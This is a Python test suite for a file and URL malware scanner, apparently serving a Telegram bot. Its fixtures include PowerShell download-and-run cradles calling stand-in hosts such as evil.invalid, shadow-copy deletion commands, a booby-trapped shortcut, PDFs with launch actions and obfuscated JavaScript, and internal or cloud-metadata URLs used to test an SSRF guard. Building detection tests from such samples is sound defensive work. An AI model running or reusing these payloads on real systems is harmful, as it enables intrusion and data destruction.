"""Comprehensive tests for enhanced malware detection, archive bypass closure,
deobfuscation, PDF/LNK/Office/URL heuristics, YARA cache, and report clarity."""
import asyncio
import base64
import struct
import tempfile
import unittest
import zipfile
from pathlib import Path
from unittest.mock import AsyncMock, patch

from scanner import pipeline, heuristics, url_scanner, yara_engine, archive_extractor
from community_guard import decide
from report_ui import render

VT_UNKNOWN = {"found": False}
VT_KNOWN_CLEAN = {
    "found": True, "total": 70, "malicious": 0, "suspicious": 0,
    "harmless": 60, "undetected": 10, "flagged_vendors": [],
}


def minimal_pe(overlay: bytes = b"") -> bytes:
    dos = b"MZ" + b"\x00" * 58 + struct.pack("<I", 0x40)
    coff = struct.pack("<HHIIIHH", 0x14C, 1, 0, 0, 0, 0xE0, 0x0102)
    opt = struct.pack(
        "<HBBIIIIIIIIIHHHHHHIIIIHHIIIIII",
        0x10B, 0, 0, 0x200, 0, 0, 0x1000, 0x1000, 0x1000,
        0x400000, 0x1000, 0x200, 4, 0, 0, 0, 4, 0, 0,
        0x2000, 0x200, 0, 2, 0, 0x100000, 0x1000, 0x100000, 0x1000, 0, 16,
    )
    opt += b"\x00" * (16 * 8)
    sect = b".text\x00\x00\x00" + struct.pack("<IIIIIIHHI", 0x200, 0x1000, 0x200, 0x200, 0, 0, 0, 0, 0x60000020)
    head = dos + b"PE\x00\x00" + coff + opt + sect
    head += b"\x00" * (0x200 - len(head))
    return head + b"\x90" * 0x200 + overlay


class EnhancedDetectionTests(unittest.TestCase):
    def _scan_offline(self, path: Path, display_name: str, vt=None):
        with patch.object(pipeline, "query_virustotal", new=AsyncMock(return_value=vt if vt is not None else VT_UNKNOWN)), \
             patch.object(pipeline, "query_malware_bazaar", new=AsyncMock(return_value={"found": False, "available": False})), \
             patch.object(pipeline, "scan_with_clamav", return_value={"scanned": True, "detected": False, "virus_name": None}):
            return asyncio.run(pipeline.scan_file_pipeline(str(path), display_name))

    def test_pdf_launch_exploit_detected_and_clean_pdf_passes(self):
        with tempfile.TemporaryDirectory() as d:
            bad = Path(d) / "invoice.pdf"
            bad.write_bytes(b"%PDF-1.7\n1 0 obj << /Type /Action /S /Launch /Win << /F (cmd.exe) /P (/c powershell) >> >> endobj\n%%EOF")
            res = self._scan_offline(bad, "invoice.pdf")
            self.assertEqual(res["verdict"], "Malicious")
            self.assertGreaterEqual(res["threat_score"], 75)

            good = Path(d) / "reading_log.pdf"
            good.write_bytes(b"%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n2 0 obj << /Type /Pages /Count 0 >> endobj\n%%EOF")
            res_clean = self._scan_offline(good, "reading_log.pdf")
            self.assertEqual(res_clean["verdict"], "Clean")

    def test_pdf_openaction_javascript_obfuscation_detected(self):
        with tempfile.TemporaryDirectory() as d:
            bad = Path(d) / "statement.pdf"
            bad.write_bytes(b"%PDF-1.7\n<< /OpenAction << /S /JavaScript /JS (eval(unescape('%61%62'))) >> >>\n%%EOF")
            res = self._scan_offline(bad, "statement.pdf")
            self.assertEqual(res["verdict"], "Malicious")

    def test_weaponized_lnk_shortcut_detected(self):
        with tempfile.TemporaryDirectory() as d:
            lnk = Path(d) / "Salary_2026.pdf.lnk"
            cmd_utf16 = "p^o^w^e^r^s^h^e^l^l -w hidden -ep bypass https://evil.invalid/a.ps1".encode("utf-16-le")
            lnk.write_bytes(b"\x4c\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 68 + cmd_utf16)
            res = self._scan_offline(lnk, "Salary_2026.pdf.lnk")
            self.assertEqual(res["verdict"], "Malicious")
            self.assertTrue(res["lnk"]["is_lnk"])

    def test_base64_encoded_powershell_deobfuscated(self):
        with tempfile.TemporaryDirectory() as d:
            ps = Path(d) / "update.ps1"
            inner = "IEX (New-Object Net.WebClient).DownloadString('http://evil.invalid/p.ps1'); vssadmin delete shadows /all"
            enc = base64.b64encode(inner.encode("utf-16-le")).decode("ascii")
            ps.write_text(f"powershell.exe -w hidden -enc {enc}\n", encoding="utf-8")
            info = heuristics.analyze_script_heuristics(str(ps))
            self.assertTrue(info["is_malicious"])
            self.assertTrue(any("Base64" in f for f in info["findings"]))

    def test_office_ooxml_remote_template_injection_detected_and_clean_docx_passes(self):
        with tempfile.TemporaryDirectory() as d:
            bad_docx = Path(d) / "letter.docx"
            with zipfile.ZipFile(bad_docx, "w") as zf:
                zf.writestr("word/document.xml", "<w:document/>")
                zf.writestr(
                    "word/_rels/settings.xml.rels",
                    '<Relationships><Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.invalid/tpl.dotm" TargetMode="External"/></Relationships>',
                )
            res_bad = self._scan_offline(bad_docx, "letter.docx")
            self.assertIn(res_bad["verdict"], ("Suspicious", "Malicious"))
            self.assertTrue(res_bad["macros"]["has_dangerous_macros"])

            good_docx = Path(d) / "notes.docx"
            with zipfile.ZipFile(good_docx, "w") as zf:
                zf.writestr("word/document.xml", "<w:document><w:body><w:p>Hello class</w:p></w:body></w:document>")
                zf.writestr("word/_rels/document.xml.rels", "<Relationships/>")
            res_good = self._scan_offline(good_docx, "notes.docx")
            self.assertEqual(res_good["verdict"], "Clean")

    def test_never_seen_exe_inside_zip_is_not_clean_and_lure_is_flagged(self):
        with tempfile.TemporaryDirectory() as d:
            z1 = Path(d) / "bundle.zip"
            with zipfile.ZipFile(z1, "w") as zf:
                zf.writestr("tool.exe", minimal_pe())
            r1 = self._scan_offline(z1, "bundle.zip", vt=VT_UNKNOWN)
            self.assertEqual(r1["verdict"], "Unverified")

            z2 = Path(d) / "docs.zip"
            with zipfile.ZipFile(z2, "w") as zf:
                zf.writestr("Invitation letter.pdf.exe", minimal_pe())
            r2 = self._scan_offline(z2, "docs.zip", vt=VT_UNKNOWN)
            self.assertEqual(r2["verdict"], "Suspicious")
            self.assertTrue(r2["scan_coverage"]["lure"])

            # Known clean archive stays Clean
            r3 = self._scan_offline(z1, "bundle.zip", vt=VT_KNOWN_CLEAN)
            self.assertEqual(r3["verdict"], "Clean")

    def test_nested_archive_depth_2_catches_hidden_payload(self):
        with tempfile.TemporaryDirectory() as d:
            inner_zip = Path(d) / "inner.zip"
            with zipfile.ZipFile(inner_zip, "w") as zf:
                zf.writestr(
                    "stage.ps1",
                    "powershell -w hidden -ep bypass -c IEX (New-Object Net.WebClient).DownloadString('http://x.invalid/a')\nvssadmin delete shadows /all\n",
                )
            outer_zip = Path(d) / "outer.zip"
            with zipfile.ZipFile(outer_zip, "w") as zf:
                zf.write(inner_zip, "inner.zip")
            r = self._scan_offline(outer_zip, "outer.zip", vt=VT_UNKNOWN)
            self.assertEqual(r["verdict"], "Malicious")

    def test_url_homoglyph_and_cloud_phishing_heuristics(self):
        # Mixed Cyrillic 'а' (\u0430) in telegram domain
        h1 = url_scanner.analyze_url_heuristics("https://telegr\u0430m-verify.com/login")
        self.assertGreaterEqual(h1["score"], 45)

        h2 = url_scanner.analyze_url_heuristics("https://aba-bank-verify.workers.dev/login")
        self.assertGreaterEqual(h2["score"], 55)

        h3 = url_scanner.analyze_url_heuristics("https://0x7f000001/drop.exe")
        self.assertGreaterEqual(h3["score"], 80)

        h_ok = url_scanner.analyze_url_heuristics("https://www.aba.com.kh/personal")
        self.assertEqual(h_ok["score"], 0)

    def test_community_guard_handles_archive_signature_detections(self):
        self.assertEqual(
            decide("Malicious", ["Archive [payload.dll] -> ClamAV: Win.Trojan.SilverFox"]).action,
            "remove",
        )
        self.assertEqual(
            decide("Malicious", ["Archive [mod.apk] -> ClamAV: PUA.Android.Adware"]).action,
            "warn",
        )

    def test_report_ui_shows_never_seen_reason_and_heuristic_fallback(self):
        unv = render({
            "filename": "unknown_setup.exe",
            "verdict": "Unverified",
            "status": "completed",
            "heuristic_findings": ["Never-seen program: no antivirus service has a record of this file yet."],
            "scan_coverage": {"clamav": True, "yara": True, "seconds": 0.42},
        }, language="en")
        self.assertIn("Never-seen executable", unv)
        self.assertIn("Engines: ClamAV · YARA (0.42s)", unv)

        lure = render({
            "filename": "Invitation.pdf.exe",
            "verdict": "Suspicious",
            "status": "completed",
            "threat_score": 45,
            "threat_label": "Disguised Program (Document Lure)",
            "detected_threats": [],
            "heuristic_findings": ["Deceptive name: double extension '.pdf.exe' makes a program look like a document."],
        }, language="en")
        self.assertIn("double extension", lure)

    def test_yara_expanded_rules_and_cache(self):
        rules = yara_engine.get_yara_rules()
        self.assertIsNotNone(rules)
        hits = {m.rule for m in rules.match(data=b"github.com/bishopfox/sliver/implant")}
        self.assertIn("C2_Framework_Sliver_Havoc_Meterpreter", hits)
        hits2 = {m.rule for m in rules.match(data=b"osascript login.keychain-db display dialog with hidden answer")}
        self.assertIn("MacOS_Infostealer_AMOS_Poseidon_AppleScript", hits2)

    def test_smart_triage_magic_byte_disguise_and_group_cloud_gating(self):
        from scanner import triage
        with tempfile.TemporaryDirectory() as d:
            # 1. Disguised PE named .jpg must promote to critical & flag disguised=True
            fake_jpg = Path(d) / "receipt.jpg"
            fake_jpg.write_bytes(minimal_pe())
            info = triage.classify_file(str(fake_jpg), "receipt.jpg")
            self.assertEqual(info["tier"], "critical")
            self.assertTrue(info["disguised"])

            # 2. Genuine JPEG in group mode must skip cloud APIs (0 VT calls) and return Clean
            real_jpg = Path(d) / "photo.jpg"
            real_jpg.write_bytes(b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00" + b"\x00" * 64)
            vt_mock = AsyncMock(return_value=VT_KNOWN_CLEAN)
            with patch.object(pipeline, "query_virustotal", new=vt_mock), \
                 patch.object(pipeline, "query_malware_bazaar", new=AsyncMock(return_value={"found": False, "available": False})), \
                 patch.object(pipeline, "scan_with_clamav", return_value={"scanned": True, "detected": False, "virus_name": None}):
                res_grp = asyncio.run(pipeline.scan_file_pipeline(str(real_jpg), "photo.jpg", scan_mode="group"))
            self.assertEqual(res_grp["verdict"], "Clean")
            self.assertEqual(res_grp["scan_coverage"]["cloud_skipped"], "group_passive_media_clean")
            vt_mock.assert_not_called()

            # 3. Clean DOCX in group mode now checks cloud APIs (only pictures/videos/GIFs/stickers skip cloud)
            clean_docx = Path(d) / "homework.docx"
            with zipfile.ZipFile(clean_docx, "w") as zf:
                zf.writestr("word/document.xml", "<w:document><w:body><w:p>Essay</w:p></w:body></w:document>")
            vt_mock2 = AsyncMock(return_value=VT_KNOWN_CLEAN)
            with patch.object(pipeline, "query_virustotal", new=vt_mock2), \
                 patch.object(pipeline, "query_malware_bazaar", new=AsyncMock(return_value={"found": False, "available": False})), \
                 patch.object(pipeline, "query_secondary_intel", new=AsyncMock(return_value={})), \
                 patch.object(pipeline, "scan_with_clamav", return_value={"scanned": True, "detected": False, "virus_name": None}):
                res_doc_grp = asyncio.run(pipeline.scan_file_pipeline(str(clean_docx), "homework.docx", scan_mode="group"))
            self.assertEqual(res_doc_grp["verdict"], "Clean")
            self.assertIsNone(res_doc_grp["scan_coverage"]["cloud_skipped"])
            vt_mock2.assert_called_once()

    def test_active_cloud_upload_all_except_media_gif_sticker(self):
        with tempfile.TemporaryDirectory() as d:
            # 1. Unknown PDF must trigger active VT upload and promote verdict if VT flags it
            unknown_pdf = Path(d) / "report_new.pdf"
            unknown_pdf.write_bytes(b"%PDF-1.4\n1 0 obj\n<<>>\nendobj\n%%EOF\n")
            vt_upload_hit = AsyncMock(return_value={
                "found": True,
                "malicious": 12,
                "suspicious": 0,
                "harmless": 0,
                "undetected": 58,
                "total": 70,
                "flagged_vendors": [
                    {"engine": "BitDefender", "category": "malicious", "result": "Trojan.PDF.Phish", "priority": 0},
                    {"engine": "ESET-NOD32", "category": "malicious", "result": "PDF/Phishing.A", "priority": 0},
                ],
                "suggested_threat": "trojan.pdf/phish",
                "uploaded_live": True,
            })
            with patch.object(pipeline, "query_virustotal", new=AsyncMock(return_value=VT_UNKNOWN)), \
                 patch.object(pipeline, "query_malware_bazaar", new=AsyncMock(return_value={"found": False, "available": True})), \
                 patch.object(pipeline, "query_secondary_intel", new=AsyncMock(return_value={})), \
                 patch.object(pipeline, "upload_and_scan_virustotal", new=vt_upload_hit), \
                 patch.object(pipeline, "upload_and_scan_metadefender", new=AsyncMock(return_value=None)), \
                 patch.object(pipeline, "scan_with_clamav", return_value={"scanned": True, "detected": False, "virus_name": None}):
                res_pdf = asyncio.run(pipeline.scan_file_pipeline(str(unknown_pdf), "report_new.pdf", scan_mode="group"))
            vt_upload_hit.assert_called_once()
            self.assertEqual(res_pdf["verdict"], "Malicious")
            self.assertEqual(res_pdf["scan_coverage"]["cloud_uploaded"], "virustotal")

            # 2. Unknown GIF / picture / video must NEVER be uploaded to cloud engines
            gif_file = Path(d) / "funny.gif"
            gif_file.write_bytes(b"GIF89a\x01\x00\x01\x00\x00\x00\x00;")
            mp4_file = Path(d) / "clip.mp4"
            mp4_file.write_bytes(b"\x00\x00\x00\x18ftypmp42\x00\x00\x00\x00mp42isom" + b"\x00" * 32)
            up_vt_never = AsyncMock(return_value=None)
            up_md_never = AsyncMock(return_value=None)
            for media_path, media_name in ((gif_file, "funny.gif"), (mp4_file, "clip.mp4")):
                with patch.object(pipeline, "query_virustotal", new=AsyncMock(return_value=VT_UNKNOWN)), \
                     patch.object(pipeline, "query_malware_bazaar", new=AsyncMock(return_value={"found": False, "available": True})), \
                     patch.object(pipeline, "query_secondary_intel", new=AsyncMock(return_value={})), \
                     patch.object(pipeline, "upload_and_scan_virustotal", new=up_vt_never), \
                     patch.object(pipeline, "upload_and_scan_metadefender", new=up_md_never), \
                     patch.object(pipeline, "scan_with_clamav", return_value={"scanned": True, "detected": False, "virus_name": None}):
                    res_m = asyncio.run(pipeline.scan_file_pipeline(str(media_path), media_name, scan_mode="full"))
                self.assertEqual(res_m["scan_coverage"]["cloud_uploaded"], False)
            up_vt_never.assert_not_called()
            up_md_never.assert_not_called()

            # 3. MetaDefender fallback triggers when VT upload is queued/rate-limited
            unknown_exe = Path(d) / "fresh_drop.exe"
            unknown_exe.write_bytes(minimal_pe())
            md_up_hit = AsyncMock(return_value={
                "found": True,
                "malicious": 6,
                "total": 30,
                "flagged_vendors": [
                    {"engine": "ESET", "result": "Win32/Trojan.Agent"},
                    {"engine": "BitDefender", "result": "Trojan.Generic.999"},
                ],
                "suggested_threat": "Win32/Trojan.Agent",
                "uploaded_live": True,
            })
            with patch.object(pipeline, "query_virustotal", new=AsyncMock(return_value=VT_UNKNOWN)), \
                 patch.object(pipeline, "query_malware_bazaar", new=AsyncMock(return_value={"found": False, "available": True})), \
                 patch.object(pipeline, "query_secondary_intel", new=AsyncMock(return_value={})), \
                 patch.object(pipeline, "upload_and_scan_virustotal", new=AsyncMock(return_value={"found": False, "upload_queued": True})), \
                 patch.object(pipeline, "upload_and_scan_metadefender", new=md_up_hit), \
                 patch.object(pipeline, "scan_with_clamav", return_value={"scanned": True, "detected": False, "virus_name": None}):
                res_exe = asyncio.run(pipeline.scan_file_pipeline(str(unknown_exe), "fresh_drop.exe", scan_mode="full"))
            md_up_hit.assert_called_once()
            self.assertEqual(res_exe["verdict"], "Malicious")
            self.assertEqual(res_exe["scan_coverage"]["cloud_uploaded"], "metadefender")

    def test_telegram_attachment_routing_dm_vs_group(self):
        from scanner.triage import classify_telegram_attachment
        photo_msg = {"photo": [{"file_id": "p1"}]}
        video_msg = {"video": {"file_id": "v1"}}
        doc_msg = {"document": {"file_id": "d1", "file_name": "app.apk"}}
        sticker_msg = {"sticker": {"file_id": "s1"}}

        # Community group automatic routing
        self.assertEqual(classify_telegram_attachment(photo_msg, is_group=True, ai_vision_enabled=True), "vision_only")
        self.assertEqual(classify_telegram_attachment(photo_msg, is_group=True, scan_media=False, ai_vision_enabled=True), "skip")
        self.assertEqual(classify_telegram_attachment(video_msg, is_group=True), "skip")
        self.assertEqual(classify_telegram_attachment(doc_msg, is_group=True), "scan_group")
        self.assertEqual(classify_telegram_attachment(sticker_msg, is_group=True), "skip")

        # Private DM & explicit /scan always run full security lab
        self.assertEqual(classify_telegram_attachment(photo_msg, is_group=False), "scan_full")
        self.assertEqual(classify_telegram_attachment(video_msg, is_group=False), "scan_full")
        self.assertEqual(classify_telegram_attachment(video_msg, is_group=True, is_explicit_scan=True), "scan_full")
        self.assertEqual(classify_telegram_attachment(doc_msg, is_group=False), "scan_full")

    def test_group_url_trusted_platform_fast_path_saves_vt_quota(self):
        vt_mock = AsyncMock(return_value=None)
        with patch.object(url_scanner, "query_virustotal_url", new=vt_mock), \
             patch.object(url_scanner, "lookup_local_url", return_value=None):
            r = asyncio.run(url_scanner.scan_url_pipeline("https://vt.tiktok.com/ZSpo2QdJ5", scan_mode="group"))
        self.assertEqual(r["verdict"], "Clean")
        vt_mock.assert_not_called()

    def test_offline_feed_url_hit_returns_malicious_without_cloud_call(self):
        vt_mock = AsyncMock(return_value=None)
        with patch.object(url_scanner, "query_virustotal_url", new=vt_mock), \
             patch.object(url_scanner, "lookup_local_url", return_value={"found": True, "source": "OpenPhish", "threat": "Phishing Site"}):
            r = asyncio.run(url_scanner.scan_url_pipeline("https://evil-login.example/auth", scan_mode="group"))
        self.assertEqual(r["verdict"], "Malicious")
        self.assertGreaterEqual(r["threat_score"], 90)
        vt_mock.assert_not_called()

    def test_metadefender_failover_when_virustotal_unavailable(self):
        with tempfile.TemporaryDirectory() as d:
            exe = Path(d) / "app.exe"
            exe.write_bytes(minimal_pe())
            md_clean = {"metadefender": {"found": True, "malicious": 0, "total": 30, "flagged_vendors": []}}
            with patch.object(pipeline, "query_virustotal", new=AsyncMock(return_value=None)), \
                 patch.object(pipeline, "query_malware_bazaar", new=AsyncMock(return_value={"found": False, "available": False})), \
                 patch.object(pipeline, "query_secondary_intel", new=AsyncMock(return_value=md_clean)), \
                 patch.object(pipeline, "scan_with_clamav", return_value={"scanned": True, "detected": False, "virus_name": None}):
                r = asyncio.run(pipeline.scan_file_pipeline(str(exe), "app.exe", scan_mode="full"))
            self.assertEqual(r["verdict"], "Clean")
            self.assertEqual(r["scan_coverage"]["reputation"], "known")

    def test_pdf_flatedecode_hex_obfuscation_and_embedded_phishing_uri(self):
        import zlib
        with tempfile.TemporaryDirectory() as d:
            # 1. Compressed FlateDecode stream with #XX hex-escaped /JavaScript + /OpenAction
            stream_data = zlib.compress(b"<< /Op#65nAction << /S /J#61vaScript /JS (eval(unescape('%61'))) >> >>")
            pdf1 = Path(d) / "compressed_exploit.pdf"
            pdf1.write_bytes(b"%PDF-1.7\n1 0 obj << /Filter /FlateDecode >>\nstream\n" + stream_data + b"\nendstream\nendobj\n%%EOF")
            res1 = self._scan_offline(pdf1, "compressed_exploit.pdf")
            self.assertEqual(res1["verdict"], "Malicious")

            # 2. PDF containing a phishing /URI link matched in offline feeds
            pdf2 = Path(d) / "bank_notice.pdf"
            pdf2.write_bytes(b"%PDF-1.7\n1 0 obj << /Type /Action /S /URI /URI (https://aba-verify-account.xyz/login) >> endobj\n%%EOF")
            with patch.object(pipeline, "lookup_local_url", return_value={"found": True, "source": "OpenPhish", "threat": "Phishing Site"}):
                res2 = self._scan_offline(pdf2, "bank_notice.pdf")
            self.assertEqual(res2["verdict"], "Malicious")
            self.assertTrue(any("PDF Embedded Link" in t for t in res2["detected_threats"]))

    def test_disguised_apk_extension_and_hidden_asset_dex_detected(self):
        with tempfile.TemporaryDirectory() as d:
            # APK renamed to .zip with a disguised DEX payload hidden under assets/logo.png
            fake_zip = Path(d) / "update.zip"
            with zipfile.ZipFile(fake_zip, "w") as zf:
                zf.writestr("AndroidManifest.xml", b"android.permission.RECEIVE_SMS")
                zf.writestr("classes.dex", b"dex\n035\x00Ldalvik/system/InMemoryDexClassLoader;")
                zf.writestr("assets/logo.png", b"dex\n035\x00hidden_stage2_payload")
            apk_res = heuristics.analyze_apk_heuristics(str(fake_zip))
            self.assertTrue(apk_res["is_apk"])
            self.assertGreaterEqual(apk_res["apk_risk_score"], 55)
            self.assertTrue(any("Disguised executable payload" in f for f in apk_res["findings"]))

    def test_xapk_split_bundle_extracts_and_catches_inner_rat_apk(self):
        with tempfile.TemporaryDirectory() as d:
            inner_apk = Path(d) / "base.apk"
            with zipfile.ZipFile(inner_apk, "w") as zf:
                zf.writestr(
                    "AndroidManifest.xml",
                    b"android.permission.BIND_ACCESSIBILITY_SERVICE\x00android.permission.RECEIVE_SMS",
                )
            xapk = Path(d) / "mod_bundle.xapk"
            with zipfile.ZipFile(xapk, "w") as zf:
                zf.write(inner_apk, "base.apk")
            self.assertTrue(archive_extractor.is_archive_file(str(xapk)))
            res = self._scan_offline(xapk, "mod_bundle.xapk", vt=VT_UNKNOWN)
            self.assertEqual(res["verdict"], "Malicious")

    def test_onenote_embedded_pe_and_script_dropper_detected(self):
        guid = b"\xe7\x16\xe3\xbd\x65\x26\x11\x45\xa4\xc4\x8d\x4d\x0b\x7a\x9e\xac"
        hdr = b"\xe4\x52\x5c\x7b\x8c\xd8\xa7\x4d" + b"\x00" * 32
        with tempfile.TemporaryDirectory() as d:
            one = Path(d) / "Invoice_2026.one"
            one.write_bytes(hdr + guid + b"\x00" * 20 + minimal_pe())
            res = self._scan_offline(one, "Invoice_2026.one")
            self.assertEqual(res["verdict"], "Malicious")
            self.assertTrue(res["onenote"]["is_malicious"])

    def test_script_multilayer_concat_charcode_and_gzip_base64_deobfuscation(self):
        import gzip
        with tempfile.TemporaryDirectory() as d:
            # 1. String concatenation + String.fromCharCode
            s1 = Path(d) / "stage.js"
            s1.write_text(
                "var a = 'down'+'load'+'string'; var b = 'inv'+'oke-exp'+'ression'; "
                "var c = String.fromCharCode(118,115,115,97,100,109,105,110,32,100,101,108,101,116,101,32,115,104,97,100,111,119,115);\n",
                encoding="utf-8",
            )
            r1 = heuristics.analyze_script_heuristics(str(s1))
            self.assertTrue(r1["is_malicious"])

            # 2. Gzip-compressed Base64 PowerShell payload
            gz_b64 = base64.b64encode(
                gzip.compress(b"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.invalid/a'); vssadmin delete shadows /all")
            ).decode("ascii")
            s2 = Path(d) / "gz.ps1"
            s2.write_text(f"$b = '{gz_b64}'\n", encoding="utf-8")
            r2 = heuristics.analyze_script_heuristics(str(s2))
            self.assertTrue(r2["is_malicious"])

    def test_local_feeds_parent_domain_lookup_and_shared_host_guard(self):
        import sqlite3
        from scanner import local_feeds
        with tempfile.TemporaryDirectory() as d:
            db_path = str(Path(d) / "feeds.db")
            conn = sqlite3.connect(db_path)
            conn.execute("CREATE TABLE malware_hashes (sha256 TEXT PRIMARY KEY, source TEXT, signature TEXT)")
            conn.execute("CREATE TABLE malicious_urls (url_sha256 TEXT PRIMARY KEY, source TEXT, threat TEXT)")
            conn.execute("CREATE TABLE malicious_domains (domain TEXT PRIMARY KEY, source TEXT, threat TEXT)")
            conn.execute("CREATE TABLE feed_meta (key TEXT PRIMARY KEY, value TEXT)")
            conn.execute("INSERT INTO malicious_domains VALUES ('evil-phish.xyz', 'PhishingDB', 'Active Phishing Domain')")
            conn.execute("INSERT INTO malicious_domains VALUES ('workers.dev', 'NoisyFeed', 'Bad')")
            conn.commit()
            conn.close()

            # Subdomain of phishing domain MUST match parent
            hit = local_feeds.lookup_local_url("https://aba-login.sub.evil-phish.xyz/auth", db_path=db_path)
            self.assertIsNotNone(hit)
            self.assertTrue(hit["found"])
            self.assertEqual(hit["match_type"], "parent_domain")

            # Subdomain of shared multi-tenant platform MUST NOT match parent workers.dev
            miss = local_feeds.lookup_local_url("https://benign-app.workers.dev/home", db_path=db_path)
            self.assertIsNone(miss)

    def test_url_scanner_ssrf_guard_and_shortener_unwrapping(self):
        # SSRF guard blocks loopback, private RFC1918, cloud metadata, and non-HTTP schemes
        self.assertFalse(url_scanner._is_public_http_url("http://127.0.0.1:8586/api/hybrid/health"))
        self.assertFalse(url_scanner._is_public_http_url("http://169.254.169.254/latest/meta-data/"))
        self.assertFalse(url_scanner._is_public_http_url("http://10.0.0.1/admin"))
        self.assertFalse(url_scanner._is_public_http_url("file:///etc/passwd"))

        # Shortener unwrapping feeds resolved phishing URL into offline feeds & heuristics
        vt_mock = AsyncMock(return_value=None)
        with patch.object(url_scanner, "resolve_redirects", new=AsyncMock(return_value="https://aba-bank-verify.top/login")), \
             patch.object(url_scanner, "lookup_local_url", side_effect=lambda u: {"found": True, "source": "OpenPhish", "threat": "Phishing"} if "aba-bank-verify.top" in u else None), \
             patch.object(url_scanner, "query_virustotal_url", new=vt_mock):
            res = asyncio.run(url_scanner.scan_url_pipeline("https://bit.ly/3fakeLink", scan_mode="group"))
        self.assertEqual(res["verdict"], "Malicious")
        self.assertEqual(res["final_url"], "https://aba-bank-verify.top/login")
        vt_mock.assert_not_called()

    def test_macho_never_seen_binary_is_unverified_not_clean(self):
        with tempfile.TemporaryDirectory() as d:
            macho = Path(d) / "installer_mac"
            macho.write_bytes(b"\xcf\xfa\xed\xfe" + b"\x00" * 512)
            res = self._scan_offline(macho, "installer_mac", vt=VT_UNKNOWN)
            self.assertEqual(res["verdict"], "Unverified")
            self.assertTrue(res["scan_coverage"]["runs_code"])

    def test_persistent_provider_429_cooldown_across_processes(self):
        import os
        from scanner import threat_intel
        with tempfile.TemporaryDirectory() as d:
            old_env = os.environ.get("NSP_INTEL_STATE_DIR")
            os.environ["NSP_INTEL_STATE_DIR"] = d
            try:
                threat_intel._PROVIDER_COOLDOWN.clear()
                threat_intel._trip_cooldown("virustotal", seconds=30.0)
                # Simulate fresh Bubblewrap subprocess by clearing in-memory dict
                threat_intel._PROVIDER_COOLDOWN.clear()
                self.assertTrue(threat_intel._is_cooled_down("virustotal"))
            finally:
                threat_intel._PROVIDER_COOLDOWN.clear()
                if old_env is None:
                    os.environ.pop("NSP_INTEL_STATE_DIR", None)
                else:
                    os.environ["NSP_INTEL_STATE_DIR"] = old_env


if __name__ == "__main__":
    unittest.main()
